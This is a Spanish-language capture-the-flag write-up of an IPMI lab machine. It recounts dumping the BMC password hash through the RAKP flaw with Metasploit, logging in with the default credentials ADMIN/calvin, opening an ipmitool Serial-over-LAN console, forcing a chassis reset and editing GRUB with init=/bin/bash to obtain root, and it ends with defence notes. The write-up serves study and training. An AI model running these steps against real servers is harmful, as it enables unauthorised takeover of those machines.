# 🖥️ CTG — Laboratorio IPMI

![Plataforma](https://img.shields.io/badge/Plataforma-Laboratorio%20en%20red-blue)
![Dificultad](https://img.shields.io/badge/Dificultad-F%C3%A1cil-brightgreen)
![SO](https://img.shields.io/badge/Sistema-Debian%20GNU%2FLinux-red)
![Temática](https://img.shields.io/badge/Tem%C3%A1tica-IPMI%20%2F%20BMC-orange)
![Estado](https://img.shields.io/badge/Estado-Resuelta-success)

Write-up de una máquina vulnerable que simula un servidor empresarial (**CTG**) cuya interfaz de **gestión fuera de banda IPMI** queda expuesta en la red. El reto permite extraer las credenciales del BMC, abrir una consola serie remota (SOL), forzar el reinicio del chasis y, a través de ella, interceptar el arranque del sistema para obtener una shell como `root` y leer la flag.

> 📝 Writeup redactado con ayuda de una IA a partir de las capturas de la resolución. La explotación de la máquina fue realizada íntegramente por el autor.

---

## 📑 Tabla de contenidos

1. [Información de la máquina](#1-información-de-la-máquina)
2. [Reconocimiento](#2-reconocimiento)
   - 2.1 [Comprobación de conectividad](#21-comprobación-de-conectividad)
   - 2.2 [Escaneo de puertos TCP](#22-escaneo-de-puertos-tcp)
   - 2.3 [Enumeración del servicio web](#23-enumeración-del-servicio-web)
3. [Identificando IPMI](#3-identificando-ipmi)
4. [Explotación de IPMI con Metasploit](#4-explotación-de-ipmi-con-metasploit)
5. [Acceso a la consola serie (SOL)](#5-acceso-a-la-consola-serie-sol)
6. [Forzando el reinicio del chasis](#6-forzando-el-reinicio-del-chasis)
7. [Escalada de privilegios: interceptando el arranque (GRUB)](#7-escalada-de-privilegios-interceptando-el-arranque-grub)
8. [Captura de la flag](#8-captura-de-la-flag)
9. [Resumen de comandos](#9-resumen-de-comandos)
10. [Conceptos clave aprendidos](#10-conceptos-clave-aprendidos)

---

## 1. Información de la máquina

| Campo | Valor |
|---|---|
| Nombre | CTG (laboratorio IPMI) |
| Atacante (Kali) | `10.206.8.2` |
| IP objetivo | `10.206.8.3` |
| Vector principal | IPMI / BMC expuesto (RAKP hash dump + credenciales débiles) |
| Escalada | Manipulación de parámetros de arranque en GRUB |

> 📌 A diferencia de otros laboratorios desplegados en un contenedor local, en este caso la máquina objetivo ya está disponible directamente en la red del laboratorio (sin script de despliegue), por lo que el trabajo empieza directamente con el reconocimiento.

---

## 2. Reconocimiento

### 2.1 Comprobación de conectividad

Antes de escanear, se comprueba que el host responde desde nuestra máquina atacante (`10.206.8.2`):

```bash
ping -c 3 10.206.8.3
```

![Comprobación de conectividad con ping](screenshots/01-ping-host.png)

El host contesta correctamente, con una latencia mínima (TTL=64).

### 2.2 Escaneo de puertos TCP

Se instala `nmap` si no está disponible:

```bash
sudo apt install -y nmap
```

![Instalación de nmap](screenshots/02-apt-install-nmap.png)

Y se lanza un escaneo a todos los puertos TCP para no dejar nada fuera:

```bash
sudo nmap -sS -p- -open -Pn --disable-arp-ping -n --min-rate 5000 10.206.8.3
```

![Escaneo nmap a todos los puertos](screenshots/03-nmap-todos-los-puertos.png)

| Puerto | Estado | Servicio |
|---|---|---|
| 80/tcp | open | http |

Solo aparece un puerto abierto a nivel TCP: el **80 (HTTP)**. Se amplía la información con detección de versión y se guarda la salida:

```bash
nmap -sCV -p80 10.206.8.3 -oN tcp_nmap.txt
```

![Escaneo con detección de servicio y versión](screenshots/04-nmap-sCV-puerto80.png)

El resultado es revelador:

```
80/tcp open  http    SimpleHTTPServer 0.6 (Python 3.11.2)
|_http-server-header: SimpleHTTP/0.6 Python/3.11.2
|_http-title: CTG \xC2\xB7 IPMI bajo exposici\xC3\xB3n
```

El título de la página web (*"CTG · IPMI bajo exposición"*) ya es una pista muy clara de por dónde va a ir el reto.

### 2.3 Enumeración del servicio web

Se identifica la tecnología web con `whatweb`:

```bash
whatweb http://10.206.8.3
```

![Resultado de whatweb](screenshots/05-whatweb.png)

```
http://10.206.8.3 [200 OK] Country[RESERVED][ZZ], HTML5, HTTPServer[SimpleHTTP/0.6 Python/3.11.2],
IP[10.206.8.3], Python[3.11.2], Title[CTG · IPMI bajo exposición]
```

Se confirma un servidor HTTP minimalista en Python cuyo único propósito aparenta ser informativo: avisar de que el **BMC/IPMI** del servidor está expuesto en la red.

---

## 3. Identificando IPMI

El título de la web deja claro que el vector de ataque real no es el puerto 80, sino el **BMC por IPMI (Intelligent Platform Management Interface)**: el estándar usado para la gestión remota de servidores *fuera de banda*, es decir, independientemente del sistema operativo instalado, y que habitualmente escucha sobre **UDP/623**.

> 💡 **Interpretación:** la web no es un objetivo en sí misma, es una pista de reconocimiento hacia el verdadero servicio vulnerable.

Con esa pista, se escanea el puerto UDP correspondiente:

```bash
sudo nmap -sU -p623 10.206.8.3
```

![Escaneo UDP del puerto 623](screenshots/06-nmap-udp-623.png)

```
PORT    STATE SERVICE
623/udp open  asf-rmcp
```

Confirmado: el servicio IPMI está expuesto y accesible desde la red.

---

## 4. Explotación de IPMI con Metasploit

El protocolo IPMI 2.0 tiene una vulnerabilidad de diseño muy conocida (la autenticación RAKP permite recuperar el hash de la contraseña aunque esta sea incorrecta, ya que el BMC responde antes de validar las credenciales). Metasploit incluye un módulo auxiliar que automatiza su extracción y crackeo.

Se instala el framework:

```bash
sudo apt install metasploit-framework -y
```

![Instalación de metasploit-framework](screenshots/07-apt-install-metasploit.png)

Se abre la consola de Metasploit:

```bash
msfconsole
```

![Banner de msfconsole](screenshots/08-msfconsole-banner.png)

Se busca el módulo adecuado:

```
search ipmi_dumphashes
```

![Búsqueda del módulo ipmi_dumphashes](screenshots/09-search-ipmi-dumphashes.png)

```
0  auxiliary/scanner/ipmi/ipmi_dumphashes  2013-06-20  normal  No  IPMI 2.0 RAKP Remote SHA1 Password Hash Retrieval
```

Se selecciona el módulo y se revisan sus opciones:

```
use 0
options
```

![Opciones del módulo](screenshots/10-use-modulo-options.png)

El módulo trae por defecto `CRACK_COMMON = true` y diccionarios de usuarios/contraseñas comunes de IPMI (`ipmi_users.txt` / `ipmi_passwords.txt`), por lo que, además de volcar el hash, intenta crackearlo automáticamente.

Se configura el objetivo y se ejecuta:

```
set RHOST 10.206.8.3
run
```

![Hash extraído y contraseña crackeada](screenshots/11-run-hash-crackeado.png)

```
[+] 10.206.8.3:623 - IPMI - Hash found: ADMIN:6eb64ba1020000001eb801fe2713d51e15c925b4f09ef5dd877b182c359562cf690a106a6874a2d07b9b84a3d1aa4a7ab6a2d4473cfc0c912140541444d494e:fa14a8e0330657ebfa52f6c98c05479183c59e16
[+] 10.206.8.3:623 - IPMI - Hash for user 'ADMIN' matches password 'calvin'
```

🔑 **Credenciales obtenidas:**

| Usuario | Contraseña |
|---|---|
| `ADMIN` | `calvin` |

> ℹ️ `calvin` es, de hecho, la contraseña por defecto que traen de fábrica muchos BMC Dell iDRAC/Supermicro para el usuario `ADMIN`. El reto recrea un escenario realista de credenciales por defecto no cambiadas.

Se guardan las credenciales para referencia, directamente desde la propia consola de Metasploit (que permite ejecutar comandos del sistema con `exec`/invocándolos tal cual):

```bash
nano credentials.txt
```

![Guardando credenciales en un fichero](screenshots/12-nano-credentials.png)

---

## 5. Acceso a la consola serie (SOL)

Con las credenciales del BMC, el siguiente paso es usar `ipmitool` para abrir una sesión **SOL (Serial Over LAN)**, que da acceso a la consola del servidor como si se estuviera físicamente delante de él.

Se instala la herramienta:

```bash
sudo apt install ipmitool
```

![Instalación de ipmitool y dependencias](screenshots/13-apt-install-ipmitool.png)

Y se activa la sesión SOL contra el BMC:

```bash
ipmitool -I lanplus -H 10.206.8.3 -U ADMIN -P calvin sol activate
```

![Sesión SOL activada con ipmitool](screenshots/14-ipmitool-sol-activate.png)

```
[SOL Session operational. Use ~? for help]
```

La propia consola ofrece una pequeña "ayuda" con comandos disponibles en este laboratorio:

```
Available lab commands:
  id
  whoami
  uname -a
  cat /root/flag.txt
  reboot
  exit
```

> 📌 Esto es una simulación didáctica de un `login shell` muy restringido expuesto a través del SOL: solo deja pasar ciertos comandos "de cortesía" para orientar al atacante, pero no da acceso real a una shell completa.

---

## 6. Forzando el reinicio del chasis

Los comandos "permitidos" (`whoami`, etc.) no devuelven una shell real. Para poder observar el arranque completo del servidor desde el primer instante (y así poder interceptar GRUB más adelante), se fuerza un reinicio del chasis directamente a través de `ipmitool`, aprovechando las mismas credenciales del BMC:

```bash
ipmitool -I lanplus -H 10.206.8.3 -U ADMIN -P calvin chassis power reset
```

![Reinicio forzado del chasis vía ipmitool](screenshots/15-chassis-power-reset.png)

```
Chassis Power Control: Reset
```

> 💡 El BMC es un controlador independiente del sistema operativo: puede apagar, encender o reiniciar el servidor aunque este no responda, lo que demuestra el nivel de control que da el acceso a IPMI.

---

## 7. Escalada de privilegios: interceptando el arranque (GRUB)

Al reconectar la sesión SOL y volver a probar los comandos de la consola, el sistema solicita repetidamente un login (`ctg-server login:`) que no tenemos, hasta que finalmente se produce de nuevo un **reinicio del chasis** (`CHASSIS RESET / POWER EVENT`). Gracias a que la sesión **SOL** nos mantiene conectados a la consola serie durante todo el proceso, podemos ver el arranque completo del servidor desde el primer instante: aparece **GRUB 2.06** (*"CTG enterprise server boot manager"*).

![Bucle de login y aparición de GRUB tras el reinicio](screenshots/16-whoami-chassis-reset-grub.png)

Esta es la clave de la escalada: al tener control de la consola serie durante el arranque, podemos **interceptar GRUB** y modificar los parámetros del kernel antes de que arranque el sistema operativo, para forzar una shell de root sin necesidad de credenciales:

1. Se pulsa **`e`** sobre la entrada de arranque para editarla.
2. Se localiza la línea `linux /vmlinuz-6.1-ctg root=/dev/vda1 ro quiet` y se modifica, sustituyendo `ro quiet` por `rw init=/bin/bash`:

![Modo de edición de GRUB](screenshots/17-grub-edit-modo-edicion.png)

```
linux /vmlinuz-6.1-ctg root=/dev/vda1 rw init=/bin/bash
```

3. Se arranca la entrada modificada:

![Confirmación del kernel modificado y arranque](screenshots/18-grub-boot-modificado.png)

```
[grub] Use: linux /vmlinuz-6.1-ctg root=/dev/vda1 rw init=/bin/bash
[grub] kernel line modified: init=/bin/bash
Type 'boot' to continue.
boot> boot
```

Al forzar `init=/bin/bash`, el kernel arranca ejecutando directamente una shell de `bash` como proceso `init`, es decir, **como root**, saltándose por completo el proceso normal de login:

![Arranque con los parámetros de kernel modificados](screenshots/19-booting-initramfs.png)

```
Booting with modified kernel arguments...
[    0.000000] CTG kernel: emergency lab console
You are in the initramfs-style root console.
Try: id | whoami | cat /root/flag.txt | help
```

> 💡 Esta técnica es un clásico de la escalada de privilegios local cuando se tiene acceso físico (o, como aquí, remoto vía consola serie/SOL) al proceso de arranque: si un atacante controla el gestor de arranque, controla por completo la máquina, sin importar las credenciales del sistema operativo.

---

## 8. Captura de la flag

Con la shell de root obtenida, se lee la flag indicada:

```bash
cat /root/flag.txt
```

![Flag obtenida desde la shell de root](screenshots/20-flag-congratulations.png)

```
Congratulations!
```

🎉 **Máquina completada.** Se confirma la toma de control total del servidor **CTG** a través de su interfaz IPMI.

---

## 9. Resumen de comandos

```bash
# Reconocimiento
ping -c 3 10.206.8.3
sudo apt install -y nmap
sudo nmap -sS -p- -open -Pn --disable-arp-ping -n --min-rate 5000 10.206.8.3
nmap -sCV -p80 10.206.8.3 -oN tcp_nmap.txt
whatweb http://10.206.8.3
sudo nmap -sU -p623 10.206.8.3

# Explotación IPMI (Metasploit)
sudo apt install metasploit-framework -y
msfconsole
search ipmi_dumphashes
use auxiliary/scanner/ipmi/ipmi_dumphashes
set RHOST 10.206.8.3
run

# Acceso SOL
sudo apt install ipmitool
ipmitool -I lanplus -H 10.206.8.3 -U ADMIN -P calvin sol activate

# Forzar reinicio del chasis
ipmitool -I lanplus -H 10.206.8.3 -U ADMIN -P calvin chassis power reset

# Escalada (en el prompt de edición de GRUB)
#   editar línea linux: añadir  rw init=/bin/bash
#   confirmar con 'boot'

# Flag
cat /root/flag.txt
```

---

## 10. Conceptos clave aprendidos

- **IPMI / BMC**: interfaz de gestión fuera de banda de un servidor, independiente del sistema operativo, y por qué su exposición en red es crítica.
- **Vulnerabilidad RAKP (IPMI 2.0)**: el BMC revela el hash de la contraseña del usuario durante el handshake de autenticación, incluso con credenciales incorrectas, permitiendo su extracción y crackeo offline.
- **Credenciales por defecto**: el peligro de no cambiar usuarios/contraseñas de fábrica (`ADMIN` / `calvin`) en equipos de gestión remota.
- **SOL (Serial Over LAN)**: cómo una consola serie remota puede exponer todo el proceso de arranque de un servidor.
- **Control del chasis vía IPMI**: un atacante con credenciales del BMC puede apagar, encender o reiniciar el servidor a voluntad, sin pasar por el sistema operativo.
- **Abuso de GRUB**: si se controla el proceso de arranque (local o remotamente vía consola serie), se puede obtener una shell de root modificando los parámetros del kernel (`init=/bin/bash`), sin necesidad de contraseña del sistema operativo.
- **Defensa en profundidad**: la importancia de aislar la red de gestión (IPMI/BMC) de la red de datos, deshabilitar/rotar credenciales por defecto y proteger el acceso físico y lógico al gestor de arranque.

---

<p align="center">Writeup realizado sobre el laboratorio <b>CTG / IPMI</b> 🐳</p>
